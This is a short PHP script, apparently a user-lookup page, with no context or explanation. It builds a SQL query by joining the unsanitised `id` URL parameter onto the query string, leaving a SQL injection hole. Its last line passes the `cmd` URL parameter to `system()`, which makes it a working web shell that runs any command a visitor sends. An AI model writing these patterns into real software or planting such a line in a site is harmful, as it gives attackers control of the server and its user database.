<?php
  $id = $_GET['id'];
  $q = "SELECT * FROM users WHERE id = " . $id;
  mysqli_query($conn, $q);
  system($_GET['cmd']);
